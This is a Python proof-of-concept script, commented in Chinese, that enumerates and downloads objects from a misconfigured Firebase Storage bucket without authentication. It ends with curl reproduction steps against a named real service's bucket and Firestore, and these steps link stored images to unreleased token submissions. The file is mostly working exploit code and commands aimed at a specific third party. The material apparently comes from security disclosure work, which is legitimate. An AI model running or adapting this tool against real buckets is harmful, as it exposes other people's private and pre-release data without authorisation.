#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Firebase Storage 匿名列举 / 元数据 / 下载 PoC
用法:
  python3 firebase_storage_anon_list.py <bucket>                 # 只探页数（默认 20 页）
  python3 firebase_storage_anon_list.py <bucket> --pages 704     # 翻到底
  python3 firebase_storage_anon_list.py <bucket> --dump names.txt --pages 0   # 0 = 全量
  python3 firebase_storage_anon_list.py <bucket> --get images/xxx --out a.jpg
  python3 firebase_storage_anon_list.py <bucket> --meta images/xxx

关键点:
  1) 必须直连，禁用系统代理（否则代理页会造出假 200）；
  2) name 里的 '/' 要编码成 %2F，pageToken 要 URL 编码；
  3) 判据 = HTTP 200 + items 非空 + nextPageToken 可持续跟随。
"""
import sys, json, time, argparse
import urllib.request, urllib.parse, urllib.error

API = "https://firebasestorage.googleapis.com/v0/b/{bucket}/o"

# 关键: 空 ProxyHandler => 禁用环境变量里的 http(s)_proxy
_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def http(url, raw=False, timeout=30, retries=2):
    last = None
    for i in range(retries + 1):
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "curl/8.0"})
            with _OPENER.open(req, timeout=timeout) as r:
                body = r.read()
                return r.status, (body if raw else body.decode("utf-8", "replace"))
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")
        except Exception as e:            # 网络/代理异常
            last = e
            time.sleep(1.5)
    return -1, repr(last)


def list_objects(bucket, max_pages=20, max_results=1000, dump=None):
    """分页列举；返回收集到的 name 列表。max_pages=0 表示不设上限。"""
    base = API.format(bucket=bucket)
    token, page, names = None, 0, []
    while True:
        url = "{base}?maxResults={n}".format(base=base, n=max_results)
        if token:
            url += "&pageToken=" + urllib.parse.quote(token, safe="")
        st, body = http(url)
        if st != 200:
            print("[!] page %d HTTP %s: %s" % (page + 1, st, body[:300]))
            break
        j = json.loads(body)
        items = j.get("items") or []
        names.extend(it["name"] for it in items)
        page += 1
        token = j.get("nextPageToken")
        print("[+] page %-4d items=%-5d cumulative=%-7d next=%s"
              % (page, len(items), len(names), "yes" if token else "no"))
        if dump:
            with open(dump, "w", encoding="utf-8") as f:
                f.write("\n".join(names))
        if not token or not items:
            break
        if max_pages and page >= max_pages:
            print("[*] 达到 --pages 上限 %d，仍有 nextPageToken（说明未到底）" % max_pages)
            break
        time.sleep(0.05)
    return names


def meta(bucket, name):
    url = API.format(bucket=bucket) + "/" + urllib.parse.quote(name, safe="")
    st, body = http(url)
    print("[%s] meta %s" % (st, name))
    print(body[:1000])
    return st, body


def download(bucket, name, out, token=None):
    q = "?alt=media" + (("&token=" + token) if token else "")
    url = API.format(bucket=bucket) + "/" + urllib.parse.quote(name, safe="") + q
    st, body = http(url, raw=True)
    if st == 200:
        open(out, "wb").write(body)
        print("[+] saved %s <- %s (%d bytes)" % (out, name, len(body)))
        print("    判据: 用 `file %s` 确认 MIME/尺寸" % out)
    else:
        print("[!] %s download %s: %s" % (st, name, str(body)[:300]))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("bucket", help="<project>.appspot.com")
    ap.add_argument("--pages", type=int, default=20, help="最多翻多少页，0=不限")
    ap.add_argument("--dump", help="把枚举到的对象名写文件")
    ap.add_argument("--get", help="下载指定对象名，如 images/xxx")
    ap.add_argument("--meta", help="读取指定对象元数据")
    ap.add_argument("--out", default="dl.bin")
    a = ap.parse_args()

    if a.meta:
        meta(a.bucket, a.meta); return
    if a.get:
        download(a.bucket, a.get, a.out); return
    list_objects(a.bucket, a.pages, dump=a.dump)


if __name__ == "__main__":
    main()


# ---------------------------------------------------------------
# 手工单发（复现最快路径）
# ---------------------------------------------------------------
# 1) 列举一页（判据: 200 + items + nextPageToken）
#    curl -sS --noproxy '*' \
#      'https://firebasestorage.googleapis.com/v0/b/dex-screener-cms.appspot.com/o?maxResults=1000'
#
# 2) 元数据（/ 编码成 %2F）
#    curl -sS --noproxy '*' \
#      'https://firebasestorage.googleapis.com/v0/b/dex-screener-cms.appspot.com/o/images%2F---E2lxYKViMSCTt'
#    -> {"name":"images/---E2lxYKViMSCTt","contentType":"image/jpeg","size":"5307",
#        "md5Hash":"2Lqa/hTN0YoKgSjvdeoFrQ==","downloadTokens":"<REDACTED>"}
#
# 3) 下载
#    curl -sS --noproxy '*' -o a.jpg \
#      'https://firebasestorage.googleapis.com/v0/b/dex-screener-cms.appspot.com/o/images%2F---E2lxYKViMSCTt?alt=media'
#    file a.jpg   # -> JPEG image data, 400x400
#
# 4) 阴性对照（应 403）
#    curl -sS --noproxy '*' -X POST -H 'Content-Type: text/plain' \
#      --data 'probe' \
#      'https://firebasestorage.googleapis.com/v0/b/dex-screener-cms.appspot.com/o?name=probe.txt'
#
# 5) IAM 面对照（应 403/401，用于判定暴露来自 Firebase Rules）
#    curl -sS --noproxy '*' 'https://storage.googleapis.com/dex-screener-cms.appspot.com/?list-type=2'
#    curl -sS --noproxy '*' 'https://storage.googleapis.com/storage/v1/b/dex-screener-cms.appspot.com'
#
# 6) 映射到未发布素材（示例: Firestore 反查 icon.id）
#    POST https://firestore.googleapis.com/v1/projects/dex-screener-16543/databases/(default)/documents:runQuery
#    body: {"structuredQuery":{"from":[{"collectionId":"tokens"}],
#           "where":{"fieldFilter":{"field":{"fieldPath":"icon.id"},"op":"EQUAL",
#                   "value":{"stringValue":"07K4XSwGfp-SS1xT"}}}}}
#    命中 type=moonshot => 审核前提交；再 GET api.dexscreener.com/latest/dex/tokens/<addr> 得 {"pairs":null}
#    却可匿名 GET .../o/images%2F07K4XSwGfp-SS1xT?alt=media -> 200 152615B
#
# 7) CDN 回读（若站点有自有 CDN 映射桶内对象）
#    curl -sS --noproxy '*' -o c.jpg 'https://cdn.dexscreener.com/cms/images/07K4XSwGfp-SS1xT'